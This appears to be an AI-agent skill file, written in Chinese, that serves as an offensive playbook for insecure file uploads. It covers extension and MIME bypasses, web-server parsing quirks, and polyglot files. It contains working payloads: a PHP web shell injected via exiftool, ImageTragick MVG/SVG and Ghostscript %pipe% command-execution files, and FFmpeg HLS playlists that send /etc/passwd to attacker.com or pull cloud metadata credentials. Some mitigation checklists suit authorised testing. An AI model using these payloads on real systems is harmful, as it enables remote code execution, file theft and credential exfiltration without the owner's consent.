---
name: upload-insecure-files
description: >-
  不安全文件上传打法手册。适用于测试上传校验、存储路径、处理管线、预览行为、覆盖风险，以及上传转 RCE 链。
---

# SKILL: 不安全文件上传 — 校验绕过、存储滥用与处理链

> **AI LOAD INSTRUCTION**：专家级文件上传攻击打法手册。当目标接受文件、导入、头像、媒体、文档或归档，而你需要完整工作流时使用：校验绕过、存储路径滥用、上传后访问、解析器利用、多租户覆盖，以及链式利用为 XSS、XXE、CMDi、路径遍历或业务逻辑影响。对于 Web 服务器解析漏洞、PUT 方法利用以及特定 CVE（WebLogic、Flink、Tomcat），请加载配套文档 [SCENARIOS.md](./SCENARIOS.md)。

## 0. 相关路由

### 扩展场景

当你需要以下内容时，也请加载 [SCENARIOS.md](./SCENARIOS.md)：
- IIS 解析漏洞 — `x.asp/` 目录解析、`;` 分号截断（`shell.asp;.jpg`）
- Nginx 解析配置错误 — `avatar.jpg/.php` 配合 `cgi.fix_pathinfo=1`
- Apache 解析 — 多扩展名、`AddHandler`、CVE-2017-15715 `\n` (0x0A) 绕过
- PUT 方法利用 — IIS WebDAV PUT+COPY、Tomcat CVE-2017-12615 `readonly` + `.jsp/` 绕过
- WebLogic CVE-2018-2894 通过 Web Service Test Page 的任意文件上传
- Apache Flink CVE-2020-17518 带路径遍历的文件上传
- 上传 + 解析漏洞链 — EXIF 中的 PHP 代码 + Nginx `/.php` path info
- 完整扩展名绕过参考表（PHP/ASP/JSP 替代扩展名、大小写变体、空字节）

将本文件作为深度上传工作流参考。同时加载：

- [path traversal lfi](../path-traversal-lfi/SKILL.md)，当文件名、解压路径或包含路径演变为文件系统控制时
- [xss cross site scripting](../xss-cross-site-scripting/SKILL.md)，当上传内容在浏览器上下文中渲染时
- [xxe xml external entity](../xxe-xml-external-entity/SKILL.md)，当接受 SVG、OOXML 或 XML 导入时
- [cmdi command injection](../cmdi-command-injection/SKILL.md)，当处理器、转换器或媒体管线执行系统工具时
- [business logic vulnerabilities](../business-logic-vulnerabilities/SKILL.md)，当配额、覆盖规则、审批或存储路径产生逻辑缺陷时
- [ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md)，当服务器为 **Apache Tomcat** 且 WAF 对 `.jsp` 在 `filename*` 中的出现进行拦截时 — Tomcat 的 `RFC2231Utility` 会将每个字符收窄为字节，因此 `1.陪sp`（U+966A 低字节 = `j`）会在磁盘上写入 `1.jsp`，而 WAF 看不到 `.jsp` 字面量

---

## 1. 核心模型

每个上传功能都应作为四个独立的信任边界来测试：

1. **接收（Accept）**：文件被存储之前进行了什么校验？
2. **存储（Store）**：文件写入到哪里，以什么名称和权限？
3. **处理（Process）**：哪些后台工具、转换器、扫描器、解析器或提取器会接触它？
4. **提供（Serve）**：它之后如何被下载、渲染、转换或共享？

许多目标只校验其中一个阶段。漏洞通常出现在与文件上传阶段不同的另一个阶段。

---

## 2. 先做侦察问题

在选择 payload 之前，先回答这些：

- 哪些扩展名被允许、拒绝或规范化？
- 后端信任扩展名、MIME 类型、magic bytes，还是三者都信任？
- 文件是否被重命名、转码、解压、扫描或重新托管？
- 获取方式是直接、代理、签名，还是由 CDN 提供？
- 一个用户能否预测或覆盖另一个用户的文件路径？
- 文件名、元数据或预览是否会回显到 HTML、日志、管理控制台或 PDF 中？

---

## 3. 校验绕过矩阵

| 校验方式 | 测试内容 |
|---|---|
| 扩展名黑名单 | 双扩展名、大小写切换、末尾点号、替代分隔符 |
| 仅 content-type | multipart `Content-Type` 不匹配、浏览器与代理重写差异 |
| 仅 magic-byte | polyglot 文件，或合法文件头加上危险尾部内容 |
| 服务端重命名 | 危险内容能否在重命名及后续渲染后存活 |
| 仅图片策略 | SVG、畸形图片加元数据、解析器差异 |
| 仅归档或导入 | zip 内容、嵌套路径名、XML 成员、解压行为 |

代表性绕过家族：

```text
shell.php.jpg
avatar.jpg.php
file.asp;.jpg
file.php%00.jpg
file.svg
archive.zip
```

这个小样本集已覆盖原先独立上传 payload 助手的主要使用场景，因此首轮选择不需要额外入口。

不要止步于上传成功。上传成功但没有危险获取或处理是不够的。

---

## 4. 存储与获取滥用

### 可预测或可控的路径

寻找类似这样的模式：

```text
/uploads/USER_ID/avatar.png
/files/org-slug/report.pdf
/cdn/tmp/<uuid>/<filename>
```

测试：

- 通过猜测 ID、slug 或 UUID 模式进行跨租户读取
- 通过复用另一个用户的文件名进行覆盖
- 文件名或归档成员中的路径规范化 bug
- 尽管有 UI 层访问控制，私有文件仍通过直接对象 URL 暴露

### 基于文件名的注入面

一个安全的文件如果 **文件名** 被回显到以下位置，仍然可能变得危险：

- 图库 HTML
- 管理员审核面板
- PDF/CSV 导出任务
- 日志、审计视图或邮件通知

如果文件名被回显，就把它当作存储型输入，而不是被动元数据。

---

## 5. 处理链攻击

价值最高的上传漏洞往往存在于异步处理器中。

### 常见处理器类别

| 处理器 | 风险 |
|---|---|
| 图片缩放或缩略图生成 | 解析器差异、ImageMagick 或库缺陷、元数据回显 |
| 视频或音频转码 | FFmpeg 风格解析与协议滥用 |
| 归档解压 | zip slip、覆盖、解压炸弹 |
| 文档导入 | CSV 公式注入、office XML 解析、宏相关流程 |
| XML 或 SVG 解析 | XXE、SSRF、本地文件泄露 |
| HTML 转 PDF 或预览渲染 | SSRF、脚本执行、本地文件引用 |
| AV 或 DLP 扫描 | 解压深度、隐藏嵌套内容、竞态条件 |

### 需要证明什么

1. 文件会被某个处理器接触。
2. 该处理器的行为与上传校验器不同。
3. 这种差异会产生影响：读取、执行、覆盖、SSRF 或存储型客户端执行。

---

## 6. 高价值利用路径

### 浏览器执行

- SVG 作为活动内容提供
- HTML 或文本上传被内联渲染
- EXIF 或文件名回显到 HTML 页面

### XML 与文档解析

- SVG XXE 用于文件读取或 SSRF
- OOXML 导入用于 XML 实体或解析器滥用
- CSV 导入用于分析员工作流中的公式执行

### 服务端执行或文件系统影响

- 图片或文档转换器调用 shell 工具
- zip slip 写到预期目录之外
- 上传转 LFI 链，使上传内容随后变为可包含

### 访问控制与共享缺陷

- 私有上传可通过可预测 URL 访问
- 审核或隔离路径仍然可公开访问
- 一个用户替换另一个用户的公开资源

---

## 7. 授权与业务逻辑检查

上传功能经常隐藏非解析器类缺陷：

- 上传配额在 UI 中强制执行，但 API 中没有
- 套餐限制在上传页面检查，但在导入端点没有检查
- 文件所有权在列表视图检查，但在直接下载或替换端点没有检查
- 审批工作流可通过直接调用最终存储端点绕过
- 删除或替换操作缺少对象级授权

当上传路径包含账户、项目或组织标识符时，始终执行 A/B 授权测试。

---

## 8. 测试顺序

1. 上传一个无害标记文件，并梳理重命名、路径和获取行为。
2. 尝试一个校验绕过样本和一个活动内容样本。
3. 检查获取是附件下载、内联渲染、转换后预览，还是后台处理。
4. 如果存在处理，按处理器家族转向：XSS、XXE、CMDi、zip slip 或 SSRF。
5. 对文件 ID、替换端点和公开 URL 执行租户边界与覆盖测试。

---

## 9. 链式利用映射

| 观察结果 | 转向 |
|---|---|
| 接受 SVG 或 XML | [xxe xml external entity](../xxe-xml-external-entity/SKILL.md) |
| 文件名或元数据被回显 | [xss cross site scripting](../xss-cross-site-scripting/SKILL.md) |
| 转换器或处理器调用 shell | [cmdi command injection](../cmdi-command-injection/SKILL.md) |
| 解压路径看起来可控 | [path traversal lfi](../path-traversal-lfi/SKILL.md) |
| 覆盖、配额、审批或租户缺陷 | [business logic vulnerabilities](../business-logic-vulnerabilities/SKILL.md) |

---

## 10. 操作员检查清单

```text
[] Confirm accept/store/process/serve stages separately
[] Test one extension bypass and one content-based payload
[] Check inline render vs forced download
[] Inspect filenames, metadata, and preview surfaces for reflection
[] Probe processing chain: image, archive, XML, document, PDF
[] Run A/B authorization on read, replace, delete, and share actions
[] Map predictable paths and public/private URL boundaries
```

---

## 11. 上传成功率模型与高级方法论

### 成功率公式

```
P(RCE via Upload) = P(bypass_detection) × P(obtain_path) × P(execute_via_webserver)
```

许多测试者只关注绕过文件类型检查，却忘了：

- **路径发现**：不知道上传路径，即使绕过成功也毫无用处
- **服务器解析**：即使上传了 `.php` 文件，如果 Web 服务器不将其作为 PHP 解析，也不会有 RCE

### 富文本编辑器路径矩阵

| 编辑器 | 常见上传路径 | 版本标识 |
|---|---|---|
| FCKeditor | `/fckeditor/editor/filemanager/connectors/` | `/fckeditor/_whatsnew.html` |
| CKEditor | `/ckeditor/` | `/ckeditor/CHANGES.md` |
| eWebEditor | `/ewebeditor/` | Admin: `/ewebeditor/admin_login.asp` |
| KindEditor | `/kindeditor/attached/` | `/kindeditor/kindeditor.js` |
| UEditor | `/ueditor/net/` or `/ueditor/php/` | `/ueditor/ueditor.config.js` |

### 校验缺陷分类（5 个维度）

| 维度 | 缺陷示例 |
|---|---|
| **位置** | 仅客户端、前后端不一致 |
| **方法** | 扩展名黑名单（不完整）、仅 MIME 检查、仅 magic bytes |
| **逻辑顺序** | 在执行检查之后才重命名、在完整上传之前就校验 |
| **范围** | 检查文件名但不检查文件内容、只检查前几个字节 |
| **执行上下文** | 上传成功，但由不同的 vhost/handler 处理该文件 |

### 响应篡改绕过

```
# If server returns allowedTypes in response for client-side validation:
# Intercept response → modify allowedTypes to include .php → upload .php
# The server never actually validates — it trusts client filtering
```

### IIS 分号解析

```
# IIS treats semicolon as parameter delimiter in filenames:
shell.asp;.jpg    → IIS executes as ASP
# NTFS Alternate Data Stream:
shell.asp::$DATA  → Bypasses extension check, IIS may execute
```

### Apache 多扩展名

```
# Apache parses right-to-left for handler:
shell.php.jpg     → May execute as PHP if AddHandler php applies
# Newline in filename (CVE-2017-15715):
shell.php\x0a     → Bypasses regex but Apache still executes as PHP
```

### Nginx cgi.fix_pathinfo

```
# With cgi.fix_pathinfo=1 (PHP-FPM):
/uploads/image.jpg/anything.php → PHP processes image.jpg as PHP!
# Upload legitimate-looking JPG with PHP code embedded
```

---

## 12. POLYGLOT 文件技术

同时在两种或更多格式下都合法的文件，可绕过特定格式的校验，同时投递危险 payload。

### GIFAR（GIF + JAR）

```text
# GIF header + JAR appended
# GIF89a header (6 bytes) + padding + JAR archive (ZIP format)
# Browser: valid GIF image
# Java: valid JAR archive → applet execution (legacy)

cat header.gif payload.jar > gifar.gif
# Passes image validation, executes as Java applet if loaded via <applet>
```

### PNG + PHP polyglot

```bash
# Inject PHP code into PNG IDAT chunk or tEXt metadata
# The PNG renders as valid image; when included via LFI, PHP code executes

# Method 1: PHP in tEXt chunk
python3 -c "
import struct
png_header = b'\x89PNG\r\n\x1a\n'
# ... minimal IHDR + IDAT + tEXt chunk containing PHP
"

# Method 2: Use exiftool to inject into comment
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.png
# Upload image.png → LFI include → PHP executes from metadata
```

### JPEG + JS polyglot

```bash
# JPEG comment marker (0xFFFE) can contain JavaScript
# If served with Content-Type: text/html (or MIME sniffing active):
exiftool -Comment='<script>alert(document.domain)</script>' photo.jpg

# Combined with content-type confusion → XSS via image upload
```

### PDF + JS polyglot

```text
# PDF header followed by JS:
%PDF-1.0
1 0 obj<</Pages 2 0 R>>endobj
2 0 obj<</Kids[3 0 R]/Count 1>>endobj
3 0 obj<</MediaBox[0 0 3 3]>>endobj
trailer<</Root 1 0 R>>
*/=alert('XSS')/*
```

---

## 13. IMAGEMAGICK 利用链

### CVE-2016-3714（ImageTragick）— 通过 Delegates 实现 RCE

ImageMagick 对某些格式转换使用“delegates”（外部程序）。特制的文件会触发 shell 命令执行：

### MVG（Magick Vector Graphics）

```text
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|id > /tmp/pwned")'
pop graphic-context
```

### SVG delegate 滥用

```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg width="640px" height="480px">
  <image xlink:href="https://example.com/image.jpg&quot;|id > /tmp/pwned&quot;" x="0" y="0"/>
</svg>
```

### Ghostscript 利用

ImageMagick 会委托 Ghostscript 处理 PDF/PS/EPS。Ghostscript 曾出现过多起沙箱逃逸：

```postscript
%!PS
userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%id > /tmp/pwned) currentdevice putdeviceprops
```

上传为 `.eps`、`.ps` 或 `.pdf` → ImageMagick 调用 Ghostscript → RCE。

### 缓解检查

```text
□ Is ImageMagick policy.xml restricting dangerous coders?
  <policy domain="coder" rights="none" pattern="MVG" />
  <policy domain="coder" rights="none" pattern="MSL" />
  <policy domain="coder" rights="none" pattern="EPHEMERAL" />
  <policy domain="coder" rights="none" pattern="URL" />
  <policy domain="coder" rights="none" pattern="HTTPS" />
□ Is Ghostscript updated and sandboxed (-dSAFER)?
```

---

## 14. FFMPEG SSRF 与本地文件读取

### HLS 播放列表文件读取

```m3u8
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
concat:http://attacker.com/header.txt|file:///etc/passwd
#EXT-X-ENDLIST
```

上传为 `.m3u8` 或 `.ts` → FFmpeg 处理它 → 文件内容与头部拼接并发送到攻击者服务器或嵌入输出视频。

### 通过 HLS 的 SSRF

```m3u8
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/iam/security-credentials/
#EXT-X-ENDLIST
```

FFmpeg 在服务端获取该 URL → 对云元数据端点的 SSRF。

### Concat 协议用于本地文件包含

```m3u8
#EXTM3U
#EXTINF:1,
concat:file:///etc/passwd|subfile,,start,0,end,0,,:
#EXT-X-ENDLIST
```

### AVI + 字幕 SSRF

创建一个带有引用 URL 的字幕轨的 AVI：
```bash
ffmpeg -i input.avi -vf "subtitles=http://169.254.169.254/latest/meta-data/" output.avi
```

---

## 15. 云存储上传注意事项

### S3 预签名 URL 滥用

```text
# Presigned URL generated for specific key and content-type:
PUT https://bucket.s3.amazonaws.com/uploads/avatar.jpg
  ?X-Amz-Algorithm=AWS4-HMAC-SHA256&...&X-Amz-SignedHeaders=host;content-type

# Abuse: if content-type is NOT in SignedHeaders:
# Change Content-Type from image/jpeg to text/html → upload XSS payload
# The signature remains valid because content-type wasn't signed

# If path is not signed (only prefix):
# Change key from uploads/avatar.jpg to uploads/../admin/config.json
```

**审计检查清单**：
```text
□ Which headers are included in SignedHeaders? (must include content-type)
□ Is the full key path signed or just a prefix?
□ Is the upload bucket the same as the serving bucket? (write to CDN-served bucket → stored XSS)
□ Is the ACL signed? (prevent setting public-read on sensitive uploads)
```

### Azure Blob Storage SAS Token

```text
# SAS token scope issues:
# Container-level SAS with write permission → write to ANY blob in container
# Service-level SAS → may allow listing/reading other blobs
# Check: sr= (signed resource), sp= (signed permissions), se= (expiry)
```

### GCS Signed URL

```text
# Similar to S3 — check if Content-Type is included in signature
# Resumable upload URLs may have broader permissions than intended
# V4 signed URLs: verify X-Goog-SignedHeaders includes content-type
```

---

## 16. CONTENT-TYPE 校验绕过

### 双扩展名

```text
shell.php.jpg          → Apache with AddHandler may execute as PHP
shell.asp;.jpg         → IIS semicolon truncation
shell.php%00.jpg       → Null byte truncation (PHP < 5.3.4, old Java)
shell.php.xxxxx        → Unknown extension → Apache falls back to previous handler
```

### MIME 嗅探利用

当服务器不发送 `Content-Type`，或缺少 `X-Content-Type-Options: nosniff` 时：

```text
# Upload file with HTML/JS content but image extension
# Browser MIME-sniffs content → executes as HTML
# Works for stored XSS even when extension validation passes
```

### Content-Type 头与扩展名不匹配

```text
# Upload request:
Content-Disposition: form-data; name="file"; filename="avatar.jpg"
Content-Type: image/jpeg

# File content: <?php system($_GET['cmd']); ?>

# Server trusts Content-Type header (image/jpeg) → passes validation
# But stores with .php extension based on other logic → executes as PHP
```

### 大小写变体

```text
shell.PhP    shell.pHP    shell.Php
shell.aSp    shell.jSp    shell.ASPX
```

### 尾部字符

```text
shell.php.      → trailing dot (Windows strips it)
shell.php::$DATA → NTFS alternate data stream (IIS)
shell.php\x20   → trailing space
shell.php%20    → URL-encoded space
```